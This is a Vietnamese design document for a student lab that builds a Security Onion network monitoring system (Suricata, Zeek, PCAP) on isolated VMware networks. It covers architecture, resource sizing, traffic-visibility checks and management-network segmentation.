# Xây dựng hệ thống giám sát và phát hiện xâm nhập mạng sử dụng Security Onion trên môi trường VMware

> **Đồ án 1 — Nền tảng Network Security Monitoring (NSM)**
> Tài liệu thiết kế & triển khai lab. Mọi hoạt động tấn công chỉ diễn ra trong mạng lab cô lập (VMnet10, no gateway).
> Các mục đánh dấu `CẦN XÁC MINH` phải kiểm chứng trên tài liệu chính thức; các mục `CẦN KIỂM THỬ` phải xác nhận sau khi dựng lab.

---

## Mục lục

1. [Giới thiệu đề tài và bài toán](#1-giới-thiệu-đề-tài-và-bài-toán)
2. [Mục tiêu, phạm vi và giới hạn](#2-mục-tiêu-phạm-vi-và-giới-hạn)
3. [Cơ sở lý thuyết](#3-cơ-sở-lý-thuyết)
4. [Phân tích yêu cầu hệ thống](#4-phân-tích-yêu-cầu-hệ-thống)
5. [Kiến trúc tổng thể](#5-kiến-trúc-tổng-thể)
6. [Thiết kế hạ tầng VMware](#6-thiết-kế-hạ-tầng-vmware)
7. [Thiết kế mạng và khả năng quan sát traffic](#7-thiết-kế-mạng-và-khả-năng-quan-sát-traffic)
8. [Thiết kế các thành phần Security Onion](#8-thiết-kế-các-thành-phần-security-onion)
9. [Luồng dữ liệu: từ traffic đến alert và điều tra](#9-luồng-dữ-liệu-từ-traffic-đến-alert-và-điều-tra)
10. [Phân tích chi tiết 7 use case](#10-phân-tích-chi-tiết-7-use-case)
11. [Bảng tổng hợp 7 use case](#11-bảng-tổng-hợp-7-use-case)
12. [Quy trình triển khai](#12-quy-trình-triển-khai)
13. [Kịch bản demo](#13-kịch-bản-demo)
14. [Phương pháp kiểm thử và đánh giá](#14-phương-pháp-kiểm-thử-và-đánh-giá)
15. [Rủi ro, giới hạn và hướng phát triển](#15-rủi-ro-giới-hạn-và-hướng-phát-triển)
16. [Tài liệu tham khảo](#16-tài-liệu-tham-khảo)

---

## 1. Giới thiệu đề tài và bài toán

### 1.1. Bối cảnh

Các tổ chức vừa và nhỏ thường gặp năm nhóm vấn đề khi muốn giám sát an ninh mạng (kế thừa phần painpoint từ khảo sát của nhóm trước, nhưng được đặt lại trọng tâm vào **khả năng quan sát mạng** thay vì vào bộ công cụ):

| # | Painpoint | Hệ quả kỹ thuật |
|---|---|---|
| P1 | Log mạng/hệ thống phân tán | Không có điểm nhìn toàn cảnh (single pane of glass), khó tương quan sự kiện |
| P2 | IDS truyền thống nhiễu cảnh báo | Tỷ lệ false positive cao, analyst "mệt mỏi cảnh báo" (alert fatigue) |
| P3 | Điều tra thủ công, thiếu full packet capture | Không truy ngược được nội dung phiên, mất bằng chứng pháp y |
| P4 | Quy trình điều tra phân mảnh qua nhiều tool | Chuyển ngữ cảnh liên tục, chậm, dễ mất dấu |
| P5 | Thiếu ngân sách/nhân lực cho SOC | Không mua được SIEM thương mại |

### 1.2. Bài toán

Đề tài tập trung trả lời ba câu hỏi nền tảng của một hệ thống NSM:

1. **Quan sát được gì?** — Security Onion thực sự "nhìn thấy" lưu lượng nào trong mạng lab, và bằng cơ chế nào.
2. **Phát hiện được gì?** — Suricata (signature) và Zeek (metadata/behavior) phát hiện và cung cấp ngữ cảnh ở mức nào cho từng loại hành vi.
3. **Chứng minh được gì?** — Analyst dựa vào trường dữ liệu cụ thể nào (alert, log, PCAP) để đi từ "nghi ngờ" đến "kết luận sự cố", và đâu là giới hạn.

Đây **không** phải đề tài "triển khai một sản phẩm thương mại cho đẹp", mà là đề tài **chứng minh một hệ thống NSM mã nguồn mở hoạt động đúng và hiểu rõ giới hạn của nó**.

---

## 2. Mục tiêu, phạm vi và giới hạn

### 2.1. Mục tiêu

- Dựng một hệ thống NSM chạy thực tế trong lab trên VMware Workstation.
- Thu thập và phân tích lưu lượng mạng bằng Suricata và Zeek.
- Phát hiện hành vi tấn công bằng luật có sẵn (ET OPEN) và luật tùy chỉnh.
- Dùng PCAP, log và alert làm bằng chứng kiểm chứng.
- Dùng SOC Console để giám sát, tìm kiếm (Hunt), điều tra (Cases) và phân tích.
- Thiết kế **7 use case** thực nghiệm có kịch bản, bằng chứng và tiêu chí pass/fail rõ ràng.

### 2.2. Phạm vi

| Trong phạm vi | Ngoài phạm vi |
|---|---|
| Giám sát mạng (NSM) lớp VMnet10 | Giám sát toàn doanh nghiệp, nhiều site |
| Suricata (NIDS + full PCAP), Zeek, SOC Console | AI/LLM/RAG/Telegram/SOAR *(để cho Đồ án 2)* |
| Elastic Agent trên VIC/ATK (host log bổ sung) | EDR thương mại, Sysmon nâng cao tùy chọn |
| Luật phát hiện network-based | Phát triển bộ rule thương mại quy mô lớn |
| 7 use case đại diện | Red-team toàn diện, khai thác 0-day |

### 2.3. Giới hạn đã biết (tuyên bố trung thực)

- **Giới hạn quan sát của VMware Workstation**: VMware Workstation **không bảo đảm** mirror toàn bộ unicast traffic giữa các VM sang NIC sniff. Việc "giám sát toàn mạng VMnet10" **phải được kiểm chứng**, không mặc định (xem [mục 7](#7-thiết-kế-mạng-và-khả-năng-quan-sát-traffic)). `CẦN KIỂM THỬ`
- **DoS trong lab ≠ DDoS thật**: Một máy ATK phát flood chỉ là **DoS/flood simulation** một nguồn, không chứng minh được một cuộc DDoS phân tán thật.
- **C2 trong lab là mô phỏng**: Chỉ tái tạo *đặc điểm giao tiếp* C2 có thể quan sát, không phải một chiến dịch C2 thực tế trên Internet.
- **Không số liệu giả**: Mọi "tỷ lệ phát hiện", "độ chính xác" chỉ được điền sau khi thực nghiệm; trước đó để `CẦN KIỂM THỬ`.

---

## 3. Cơ sở lý thuyết

### 3.1. Network Security Monitoring (NSM)

NSM là quá trình **thu thập, phân tích và leo thang** các dấu hiệu từ lưu lượng mạng để phát hiện và phản ứng với xâm nhập. NSM dựa trên giả định: *kẻ tấn công rồi cũng để lại dấu vết trên mạng*. Ba loại dữ liệu NSM cốt lõi:

- **Full content data** (PCAP): gói tin ở mức packet — chi tiết nhất về nội dung, tốn lưu trữ nhất.
- **Session/transaction data** (Zeek logs): metadata và ngữ cảnh giao tiếp mỗi phiên (ai nói với ai, bao lâu, bao nhiêu byte).
- **Alert data** (Suricata): cảnh báo và thông tin phát hiện khi traffic khớp một dấu hiệu đã biết.

> Vai trò trong kiến trúc: ba loại dữ liệu bổ trợ nhau — alert dẫn đường, session data cho ngữ cảnh, full content data cho chi tiết packet.
>
> **Lưu ý quan trọng về tính độc lập của bằng chứng:** PCAP, Zeek log và Suricata alert trong lab này **đều phát sinh từ cùng một network sensor** (NIC sniff của Security Onion). Do đó chúng **không phải là ba nguồn độc lập** — nếu sensor bỏ sót traffic (mirror kém) hoặc bị đánh lừa, cả ba cùng thiếu. Để **xác nhận độc lập**, cần đối chiếu thêm với **host logs / application logs** (ví dụ Elastic Agent trên VIC) — nguồn sinh ra ở một điểm khác.

### 3.2. IDS/NSM: Signature-based vs Behavior/Anomaly

| Tiêu chí | Signature-based (Suricata) | Behavior/metadata (Zeek) |
|---|---|---|
| Nguyên lý | Khớp mẫu đã biết (rule) | Ghi lại hành vi, không phán xét |
| Mạnh khi | Mối đe dọa đã biết, có IOC | Điều tra, hunt, phát hiện bất thường qua phân tích |
| Yếu khi | Biến thể mới, payload mã hóa/thay đổi | Không "cảnh báo" sẵn, cần analyst đọc log |
| Output | Alert (sid, msg, severity) | conn.log, dns.log, http.log, ssl.log, files.log… |

**Vì sao cần cả hai (trả lời câu hỏi phản biện kinh điển):** Suricata trả lời *"có khớp mối đe dọa đã biết không?"*; Zeek trả lời *"chuyện gì thực sự đã diễn ra trên mạng?"*. Một alert Suricata đơn lẻ dễ là false positive; Zeek conn.log/http.log cho ngữ cảnh để xác nhận hoặc bác bỏ.

### 3.3. Suricata

IDS/IPS đa luồng, phân tích ở tầng packet và application. Tính năng dùng trong lab:
- Rule matching (ET OPEN ruleset + custom local rules).
- Protocol detection, TLS/HTTP/DNS parsing, file extraction.
- Xuất `eve.json` (EVE — Extensible Event Format) chứa `alert`, `flow`, `http`, `dns`, `tls`, `fileinfo`…

> **Không bịa** tên field/sid. Khi viết rule custom, phải nêu rõ logic và các trường kiểm tra; các sid của ET OPEN phải tra cứu thực tế (`CẦN XÁC MINH`).

### 3.4. Zeek

Khung phân tích mạng tạo log giao dịch chi tiết. Log quan trọng: `conn.log`, `dns.log`, `http.log`, `ssl.log`, `files.log`, `ftp.log`, `weird.log`, `notice.log`. Zeek không "chặn" — nó **mô tả**. Trong Security Onion, log Zeek được đẩy vào Elasticsearch, truy vấn qua SOC Hunt.

### 3.5. Khái niệm Alert — Event — Log — Incident

```
Packet/Flow  →  Log/Event (Zeek, metadata)        : "Đã xảy ra chuyện gì"
             →  Alert (Suricata khớp rule)          : "Chuyện này đáng ngờ theo rule X"
             →  (Analyst tương quan + xác minh)      : điều tra
             →  Incident (được xác nhận + mở Case)   : "Đây là sự cố thật"
```

- **Alert generation ≠ Detection success ≠ Incident confirmation**. Có alert chưa chắc có tấn công (false positive); có tấn công chưa chắc có alert (false negative).
- **False Positive (FP)**: cảnh báo nhưng không có tấn công thật.
- **False Negative (FN)**: có tấn công nhưng không cảnh báo.

### 3.6. Phương pháp điều tra & kiểm chứng (pivot)

Quy trình chuẩn của analyst trong SOC Console: **Alert → Hunt (truy vấn log) → PCAP (xem gói) → CyberChef (giải mã) → Cases (ghi nhận)**. Mỗi bước thu hẹp giả thuyết và tích lũy bằng chứng.

---

## 4. Phân tích yêu cầu hệ thống

### 4.1. Yêu cầu chức năng

| # | Yêu cầu | Thành phần đáp ứng |
|---|---|---|
| F1 | Quan sát lưu lượng VMnet10 | NIC sniff + Suricata/Zeek |
| F2 | Phát hiện tấn công đã biết | Suricata + ruleset |
| F3 | Cung cấp ngữ cảnh phiên | Zeek logs |
| F4 | Lưu full packet | Suricata full PCAP (`/nsm/suripcap/`) |
| F5 | Giao diện giám sát & điều tra | SOC Console (Alerts/Hunt/PCAP/Cases/Dashboards) |
| F6 | Thu thập host log (bổ sung) | Elastic Agent trên VIC/ATK |
| F7 | Luật tùy chỉnh | Local NIDS rules |

### 4.2. Yêu cầu phi chức năng

- Độ trễ ingest thấp (gần realtime) `CẦN KIỂM THỬ`.
- Triển khai lặp lại được (reproducible) từ ISO + Setup Wizard.
- Tài nguyên khả thi trên 1 host vật lý 64 GB RAM.
- Cô lập an toàn: lab không có đường ra Internet khi diễn tập.

### 4.3. Chế độ cài đặt và yêu cầu tài nguyên — **ĐÃ ĐỐI CHIẾU TÀI LIỆU CHÍNH THỨC**

> **Quyết định kiến trúc đã chốt (có lý do kỹ thuật, đã xác minh):** Dùng **Standalone mode**, **không** dùng Eval mode. Lý do: đồ án có cài **Elastic Agent** trên VIC/ATK để thu host log; mà theo tài liệu chính thức, để nhận log từ Elastic Agent thì Security Onion **phải chạy Logstash**, trong khi **Eval và Import mode không chạy Logstash/Redis**. Do đó chỉ **Standalone** (hoặc Distributed) mới nhận được log Elastic Agent. Nếu bỏ Elastic Agent thì Eval mới khả thi — nhưng như vậy mất yêu cầu F6, nên chọn Standalone.

**Bảng min specs chính thức (Security Onion, đã đối chiếu docs):**

| Chế độ | Mục đích | CPU | RAM | Storage | NIC |
|---|---|---|---|---|---|
| Import | Nhập PCAP/EVTX offline, không sniff live, **không Logstash** | 2 | 4 GB | 100 GB | 1 |
| Eval | 1 máy sniff live, **không Logstash/Redis**, không cho production | 4 | 8 GB | 200 GB | 2 |
| **Standalone (CHỌN)** | Tất cả dịch vụ trên 1 node, chạy Logstash → nhận Elastic Agent | **4** | **24 GB** | **200 GB** | **2** |
| Distributed | Manager + Search + Forward nodes | — | — | — | — |

- **Điều chỉnh so với bản nháp:** VM1 disk **100 GB → 200 GB** (đúng min Standalone). RAM **24 GB là SÀN TUYỆT ĐỐI**; tài liệu khuyến nghị cân nhắc **32 GB trở lên nếu giám sát dù chỉ một ít traffic**, và ở mức 24 GB nên bật **swap**. Host 64 GB vẫn đủ cho VM1 ở 24–32 GB.
- Đây là **min bare-metal**; yêu cầu tăng khi bật thêm dịch vụ, giám sát nhiều traffic và nạp nhiều log. Khi dựng lab phải đo thực tế. `CẦN KIỂM THỬ`

> **Lưu ý phiên bản:** Tài liệu chính thức hiện phục vụ ở nhánh `docs.securityonion.net/en/3/` (dòng 3.x, ví dụ build 3.3.0). Bảng min specs và cơ chế PCAP dưới đây lấy từ nhánh này; **xác nhận lại đúng build khi cài**. `CẦN XÁC MINH`

---

## 5. Kiến trúc tổng thể

### 5.1. Sơ đồ kiến trúc tổng thể

```mermaid
flowchart LR
    subgraph HOST["Windows 11 Host — Analyst Workstation (8 vCPU, 64GB, 500GB+)"]
        BROWSER["Trình duyệt HTTPS<br/>truy cập SOC Console"]
    end

    subgraph MGMT["VMnet1 — Management 10.10.1.0/24"]
        direction TB
        SO_MGMT["Security Onion<br/>NIC quản trị 10.10.1.2"]
    end

    subgraph LAB["VMnet10 — Lab isolated 10.10.10.0/24 (no gateway)"]
        direction TB
        ATK["ATK (VM2)<br/>lab 10.10.10.10"]
        VIC["VIC (VM3)<br/>lab 10.10.10.20"]
        MS2["MS2 (VM4) Metasploitable2<br/>lab 10.10.10.30"]
    end

    SO_SNIFF["Security Onion<br/>NIC sniff (no IP)<br/>Suricata (NIDS+PCAP) + Zeek"]

    BROWSER -- "HTTPS 10.10.1.1→10.10.1.2 (quản trị)" --> SO_MGMT
    ATK -. "traffic kiểm thử (unicast)" .-> VIC
    ATK -. "traffic kiểm thử" .-> MS2
    VIC -. "traffic" .-> MS2
    LAB == "Live capture (CẦN KIỂM THỬ mirror)" ==> SO_SNIFF
    ATK -- "Elastic Agent (system/auth log) via VMnet1" --> SO_MGMT
    VIC -- "Elastic Agent (host log) via VMnet1" --> SO_MGMT
    SO_SNIFF --- SO_MGMT

    classDef trust stroke-dasharray: 5 5;
    class LAB trust;
```

**Chú thích luồng:**
- **Nét liền (quản trị):** Host → SOC Console; Elastic Agent của VIC/ATK → Security Onion, đi qua **VMnet1** (management), không đi qua đường sniff.
- **Nét chấm (traffic kiểm thử):** ATK ↔ VIC ↔ MS2 trong **VMnet10**.
- **Nét đậm (giám sát):** traffic VMnet10 được NIC sniff quan sát — **có điều kiện**, phụ thuộc mirror (mục 7).
- **Trust Boundary:** bao quanh VMnet10 — vùng "bẩn", nơi diễn ra tấn công; Management là vùng "sạch".

### 5.2. Lý do thiết kế (không chỉ vẽ lại sơ đồ VMware)

| Quyết định thiết kế | Lý do kỹ thuật |
|---|---|
| **Tách 2 mạng** (VMnet1 quản trị, VMnet10 lab) | Bảo đảm traffic quản trị (SOC, Elastic Agent) **không lẫn** vào traffic cần giám sát; analyst điều khiển hệ thống mà không tạo nhiễu trên đường sniff; cô lập vùng tấn công. |
| **NIC sniff không IP** | Interface ở chế độ nghe thuần, giảm bề mặt tấn công vào chính sensor; đúng mô hình tap/span. |
| **MS2 không cài Elastic Agent** | Metasploitable 2 quá cũ/dễ vỡ; cố tình **chỉ giám sát qua network** để chứng minh năng lực NSM thuần (không phụ thuộc host log). |
| **VIC/ATK cài Elastic Agent** | Có thêm host log để đối chiếu network vs endpoint, phục vụ use case cần ngữ cảnh host. |
| **Host không cài agent** | Host chỉ là workstation truy cập SOC; giữ host sạch, tránh nhiễu. |
| **VMnet8 NAT tạm thời** | Chỉ để tải package/image lúc cài; **gỡ sau khi cài** để lab thật sự cô lập. |

---

## 6. Thiết kế hạ tầng VMware

### 6.1. Máy vật lý (Host)

- Windows 11, CPU 8 vCPU, RAM 64 GB, Disk ≥ 500 GB.
- Vai trò: chạy VMware Workstation + truy cập SOC Console qua `https://10.10.1.2`.
- **Không** cài Elastic Agent trên host.

### 6.2. Bảng cấp phát VM

| VM | Vai trò | vCPU | RAM | Disk | NIC quản trị (VMnet1) | NIC lab (VMnet10) | Elastic Agent |
|---|---|---|---|---|---|---|---|
| VM1 | Security Onion (Standalone) | 4 | 24 GB* | **200 GB** | 10.10.1.2 | NIC **sniff**, no IP | — (bản thân là sensor) |
| VM2 | ATK (Attacker) | 2 | 2–4 GB | 20–40 GB | 10.10.1.10 | 10.10.10.10 | Có (nếu OS hỗ trợ) |
| VM3 | VIC (Victim) | 2 | 2–4 GB | 20–40 GB | 10.10.1.20 | 10.10.10.20 | Có (nếu tương thích) |
| VM4 | MS2 (Metasploitable 2) | 1 | 512 MB–1 GB | 8 GB | — | 10.10.10.30 | Không |

> `*` VM1: RAM 24 GB là **sàn** của Standalone; nâng 32 GB nếu host cho phép và khi giám sát traffic (xem 4.3). Đĩa 200 GB theo min chính thức.

### 6.3. Lựa chọn OS cho ATK (không mặc định Kali)

- **Không bắt buộc Kali Linux.** Các use case trong lab (nmap scan, brute-force FTP, SQLi vào DVWA, flood một nguồn, exfil HTTP) chỉ cần vài công cụ lẻ.
- Phương án nhẹ hơn: một bản Linux tối giản (ví dụ Ubuntu Server/Debian netinst) + cài riêng `nmap`, `hydra`, `hping3`, `curl`, client FTP. Ưu điểm: nhẹ RAM/disk, khởi động nhanh, dễ kiểm soát công cụ.
- Nếu đã quen hệ sinh thái Kali và tài nguyên cho phép, vẫn dùng được; lựa chọn phải nêu lý do.

### 6.4. Thứ tự cài đặt & gỡ NAT

1. Tạo VMnet1 (host-only), VMnet10 (host-only, **bỏ** "Connect a host virtual adapter"/gateway → isolated).
2. Gắn tạm VMnet8 (NAT) cho VM1/ATK/VIC/MS2 để tải package/update.
3. Cài & cập nhật Security Onion, Elastic Agent, công cụ.
4. **Gỡ NIC NAT** (VMnet8) khỏi các VM. Lab trở thành cô lập.
5. Snapshot "clean baseline" từng VM để khôi phục sau mỗi use case.

---

## 7. Thiết kế mạng và khả năng quan sát traffic

> **Đây là phần kỹ thuật đặc biệt — không được bỏ qua.** Một trong những câu hỏi phản biện nguy hiểm nhất: *"Làm sao chứng minh Security Onion thật sự thấy traffic giữa ATK và VIC?"*

### 7.1. Vấn đề: VMware Workstation không tự mirror unicast

Trong một virtual switch (VMnet), traffic **unicast** giữa hai VM về nguyên tắc chỉ được chuyển tới cổng đích, **không tự động** nhân bản sang cổng của VM thứ ba (Security Onion). Khác với switch vật lý có SPAN/port-mirror, **VMware Workstation không cung cấp cấu hình port-mirroring chính thức** như switch quản lý. `CẦN XÁC MINH`

Hệ quả: nếu không xử lý, NIC sniff có thể **chỉ thấy broadcast/multicast + traffic của chính nó**, chứ không thấy toàn bộ phiên ATK↔VIC. **Không được tuyên bố "giám sát toàn mạng" trước khi kiểm chứng.**

> **Củng cố bằng khuyến nghị chính thức:** Tài liệu/thực hành của Security Onion khuyến nghị dùng **TAP thay vì SPAN port** để thu traffic đáng tin cậy — hàm ý rằng kể cả cơ chế mirror cũng có điểm yếu, nên **promiscuous mode không tương đương port mirroring** và càng không bảo đảm thấy mọi unicast. Trong VMware Workstation (không có SPAN quản lý), đây chính là rủi ro cần kiểm chứng. `CẦN XÁC MINH`

### 7.2. Các cơ chế giúp quan sát được (phải bật & kiểm chứng)

- **Promiscuous mode trên NIC sniff**: cho card nhận cả frame không gửi tới MAC của nó. Trên VMware Workstation (host Windows), promiscuous mode phụ thuộc quyền và cấu hình virtual switch; **phải kiểm tra** NIC sniff thực sự nhận được frame của phiên ATK↔VIC. `CẦN KIỂM THỬ`
- **Kiến trúc "traffic đi qua sensor"**: thay vì kỳ vọng switch mirror, có thể thiết kế để traffic **buộc phải đi qua** Security Onion (ví dụ SO đóng vai gateway/bridge của VMnet10). Đây là thay đổi topology — nếu áp dụng, **phải cập nhật sơ đồ** và giải thích (xem 7.4).

### 7.3. Phương án kiểm chứng (bắt buộc, trước mọi use case)

Chạy một bài test "visibility" trước khi tin vào bất kỳ kết quả phát hiện nào:

```bash
# Trên Security Onion, tại NIC sniff (giả định tên interface là ens35 — KIỂM TRA bằng `ip a`)
sudo tcpdump -i ens35 -nn host 10.10.10.10 and host 10.10.10.20
```

```bash
# Trên ATK, sinh traffic unicast tới VIC (ví dụ ping / kết nối dịch vụ)
ping -c 4 10.10.10.20
```

**Tiêu chí:** nếu `tcpdump` trên NIC sniff **thấy** gói ICMP giữa 10.10.10.10 ↔ 10.10.10.20 → visibility OK cho unicast. Nếu **không thấy** → mirror chưa đạt, phải chuyển phương án (7.4). Lưu ảnh/đầu ra làm bằng chứng. `CẦN KIỂM THỬ`

> Có thể dùng Wireshark trên host để quan sát tương tự; nhưng bằng chứng quyết định là tại **chính NIC sniff** của Security Onion.

### 7.4. Phương án thay thế nếu mirror không đạt

| Phương án | Mô tả | Đánh đổi |
|---|---|---|
| **A. SO làm bridge/gateway VMnet10** | Mọi traffic lab đi xuyên qua SO → chắc chắn thấy | Thay đổi topology; SO thành single point; cần cấu hình routing/bridge |
| **B. Inline qua 2 NIC lab** | SO có 2 NIC lab, kẹp giữa các đoạn mạng | Phức tạp hơn, gần mô hình tap vật lý |
| **C. Chấp nhận giới hạn** | Chỉ giám sát traffic tới/từ một segment nhất định | Nêu rõ "không giám sát toàn bộ" trong báo cáo |

Nếu đổi sang A/B, **cập nhật lại sơ đồ mục 5.1** và ghi chú lý do. Tuyệt đối không viết báo cáo như thể toàn mạng được giám sát khi chưa chứng minh.

### 7.5. Bảng mạng

| Mạng | Subnet | Vai trò | Ghi chú |
|---|---|---|---|
| VMnet1 | 10.10.1.0/24 | Management | Host 10.10.1.1, SO 10.10.1.2 |
| VMnet10 | 10.10.10.0/24 | Lab isolated | **No gateway**, vùng tấn công |
| VMnet8 | NAT | Tạm thời | Tải package khi cài, **gỡ sau** |

### 7.6. Phân tách Management / Lab — **cơ chế kiểm soát cụ thể** (không chỉ nói "đã tách")

> **Vấn đề:** ATK và VIC mỗi máy có **hai NIC** — một ở VMnet1 (mgmt, để Elastic Agent gửi log về SO) và một ở VMnet10 (lab). Nếu không kiểm soát, ATK/VIC trên VMnet1 có thể chạm tới SOC Console (`10.10.1.2:443`), SSH của SO, hoặc các cổng quản trị khác. "Đã phân tách mạng" chỉ có giá trị khi **có cơ chế thực thi cụ thể**.

**Nguyên tắc:** VMnet1 chỉ phục vụ **quản trị** + **đúng các kết nối Elastic Agent cần**; ATK/VIC **không** được chạm SOC Console/SSH/cổng quản trị; **không** forwarding/routing giữa VMnet10 ↔ VMnet1.

| # | Kiểm soát | Thành phần **chịu trách nhiệm thực thi** | Chi tiết |
|---|---|---|---|
| C1 | Chỉ analyst host (10.10.1.1) được vào SOC Console (443) & SSH (22) của SO | **Host firewall của Security Onion** (Administration → Configuration → **firewall → hostgroups**) | Thêm 10.10.1.1 vào hostgroup `analyst`; **không** thêm ATK/VIC vào đó |
| C2 | ATK/VIC chỉ được mở đúng cổng Elastic Agent/Fleet tới SO | **Host firewall của Security Onion** | Thêm IP mgmt của ATK/VIC (10.10.1.10/20) vào hostgroup `elastic_agent_endpoint`; chỉ hostgroup này mở cổng agent cần thiết. Cổng cụ thể `[NEED CONFIRMATION]` theo build (Fleet/Logstash/ES) |
| C3 | ATK/VIC **không** tự ý kết nối ra VMnet1 ngoài cổng agent | **Host firewall trên chính ATK/VIC** (iptables / Windows Firewall) | Outbound trên NIC VMnet1: chỉ cho tới `10.10.1.2` ở cổng agent; **drop** phần còn lại tới `10.10.1.0/24` (gồm 443/22) |
| C4 | Không định tuyến/bắc cầu giữa hai mạng | **Cấu hình VM + OS** | VMware host-only (VMnet1, VMnet10) **không route** giữa nhau theo mặc định; thêm: tắt IP forwarding trên ATK/VIC (`net.ipv4.ip_forward=0`), không bật ICS/bridging |
| C5 | Sensor không bị chạm qua NIC sniff | **Thiết kế NIC** | NIC sniff **không IP** (mục 5.2) → không có bề mặt L3 trên VMnet10 |

**Cách kiểm chứng (sau khi dựng):**
```bash
# Từ ATK (NIC mgmt 10.10.1.10) — KỲ VỌNG BỊ CHẶN:
curl -k --max-time 5 https://10.10.1.2        # SOC Console → phải TIMEOUT/REFUSED
ssh -o ConnectTimeout=5 analyst@10.10.1.2      # SSH → phải bị chặn
# Và KỲ VỌNG THÔNG cổng agent tới SO (thay <port> bằng cổng Fleet/agent đã xác minh):
nc -vz -w5 10.10.1.2 <port_agent>              # phải OPEN
```
> Lưu các kết quả này làm bằng chứng phân tách. `CẦN KIỂM THỬ`. Nếu chưa xác minh được cổng agent chính xác, đánh dấu `[NEED CONFIRMATION]` và tra tài liệu Elastic Agent/Fleet của đúng build trước khi chốt C2/C3.

---

## 8. Thiết kế các thành phần Security Onion

### 8.1. Bảng thiết kế thành phần

| Thành phần | Vai trò | Input | Output | Kết nối | Lý do lựa chọn |
|---|---|---|---|---|---|
| **NIC sniff** | Thu traffic live | Frame VMnet10 | Gói thô cho Suricata/Zeek | Gắn promiscuous | Điểm thu NSM, không IP để an toàn |
| **Suricata** | NIDS signature | Gói từ sniff | Alert (eve.json) | → Elastic | Phát hiện mối đe dọa đã biết, parse protocol |
| **Zeek** | Phân tích phiên | Gói từ sniff | conn/dns/http/ssl/ftp/files.log | → Elastic | Ngữ cảnh điều tra, metadata giàu |
| **Suricata PCAP** | Full packet capture (ghi `/nsm/suripcap/`) | Gói từ sniff | PCAP trên đĩa | ← SOC PCAP | Bằng chứng gốc, pivot từ alert. **Ở Standalone, chính Suricata ghi full PCAP** (không phải Stenographer) |
| **Elasticsearch** | Lưu trữ & chỉ mục | Log/alert | API truy vấn | ← Logstash/Agent | Tìm kiếm nhanh cho Hunt |
| **Logstash/Redis** | Pipeline & hàng đợi | Log thô | Log chuẩn hóa | nội bộ | Chống nghẽn, chuẩn hóa |
| **Elastic Agent** (VIC/ATK) | Host log | System/auth/Sysmon | Log về SO qua VMnet1 | → Fleet | Đối chiếu network↔endpoint |
| **SOC Console** | Giao diện analyst | ES data | Alerts/Hunt/PCAP/Cases/Dashboards | ← Host HTTPS | Điều tra liền mạch, pivot |

> Tên log/field (conn.log, eve.json, …) là của Zeek/Suricata — **không bịa thêm**. Index/field hiển thị trong SOC phải tra cứu đúng phiên bản khi viết rule/truy vấn. `CẦN XÁC MINH`

> **Đính chính kỹ thuật quan trọng (PCAP engine):** Bản nháp trước ghi "Stenographer" cho full packet capture. Đã đối chiếu tài liệu: với **cài mới ở Eval/Standalone**, full packet capture do **Suricata** ghi (`/nsm/suripcap/`); Stenographer chỉ là mặc định cho các deployment khác (distributed) và có thể chuyển sang Suricata. Vì ta chọn **Standalone** nên **Suricata đảm nhiệm PCAP**.
>
> **Giới hạn bằng chứng của Suricata PCAP — phân biệt ba loại giới hạn (phải nêu khi bảo vệ):**
> 1. **Capture limit (BPF/disk):** traffic bị lọc BPF hoặc đĩa đầy → không ghi. Đây là giới hạn thu.
> 2. **Stream depth:** Suricata có thể dừng ghi PCAP cho một flow sau khi flow đạt một ngưỡng độ sâu stream. Tài liệu Suricata-PCAP của Security Onion (nhánh 2.4) nêu giá trị **1 MB** như mặc định. **`[NEED CONFIRMATION]`: phải kiểm tra lại giá trị này trên đúng build Security Onion 3.3.0 đang dùng — không khẳng định 1 MB là mặc định của 3.3.0 khi chưa xem cấu hình.** Cách kiểm tra: Administration → Configuration → Suricata → `pcap`/`stream` (hoặc xem `suricata.yaml` `stream.reassembly.depth`). Nếu chưa xem được, coi 1 MB là **giá trị dự kiến**, không phải sự thật đã xác minh.
> 3. **File extraction depth:** việc Zeek/Strelka **trích xuất file** có ngưỡng riêng, **khác** với stream depth của PCAP; một file có thể được trích xuất/hash dù PCAP của flow bị cắt, và ngược lại.
>
> Hệ quả: với flow lớn (UC06/UC07), **một phần nội dung có thể không nằm trong PCAP**; đừng mặc định PCAP luôn đầy đủ. Nếu cần toàn bộ nội dung flow lớn, điều chỉnh cấu hình và ghi rõ. `CẦN KIỂM THỬ`

### 8.2. SOC Console — các màn hình dùng trong đồ án

- **Alerts**: dòng cảnh báo Suricata/ElastAlert.
- **Hunt**: truy vấn log (Zeek + alert) theo IOC, thời gian, IP, port.
- **PCAP**: tải/xem gói liên quan một alert.
- **Dashboards**: tổng quan số lượng sự kiện.
- **Cases**: mở hồ sơ, gán bằng chứng, theo dõi điều tra.

---

## 9. Luồng dữ liệu: từ traffic đến alert và điều tra

### 9.1. Sơ đồ luồng dữ liệu

```mermaid
flowchart LR
    T["Traffic VMnet10<br/>(ATK/VIC/MS2)"] --> CAP["Network Capture<br/>(NIC sniff, promiscuous)"]
    CAP --> SUR["Suricata<br/>(signature match)"]
    CAP --> ZEEK["Zeek<br/>(session metadata)"]
    CAP --> STENO["Suricata PCAP<br/>(full PCAP /nsm/suripcap/)"]
    SUR --> ALERT["Alerts (eve.json)"]
    ZEEK --> LOGS["Logs (conn/http/dns/ssl/ftp...)"]
    ALERT --> ES["Elasticsearch"]
    LOGS --> ES
    ES --> SOC["SOC Console<br/>Alerts / Hunt / Dashboards"]
    STENO -. "pivot từ alert" .-> PCAPUI["SOC - PCAP"]
    SOC --> INV["Analyst Investigation<br/>(Hunt→PCAP→CyberChef→Cases)"]
    PCAPUI --> INV
    INV --> CASE["Incident confirmed → Case"]
```

### 9.2. Giải thích vai trò (trả lời các câu hỏi lý thuyết)

- **Suricata xử lý phần nào?** Khớp signature trên packet/flow → sinh *alert* khi thấy mẫu đã biết (payload SQLi, chuỗi brute-force, kết nối tới IOC…). Mạnh để "gắn cờ".
- **Zeek xử lý phần nào?** Ghi *mọi* phiên dù có alert hay không → cung cấp ngữ cảnh: ai kết nối ai, bao nhiêu byte, HTTP URI/host, DNS query, FTP command, file hash. Mạnh để "giải thích".
- **Hai thành phần bổ trợ nhau:** Suricata chỉ điểm → Zeek dựng lại câu chuyện → PCAP cho chi tiết packet.
- **PCAP có vai trò gì?** Cung cấp **bằng chứng ở mức packet** (nội dung gói); dùng khi alert/log chưa đủ chi tiết. **Không** phải "không thể chối cãi" — PCAP vẫn phụ thuộc sensor thu đúng và đủ (mirror, stream depth), và có thể thiếu/bị cắt.
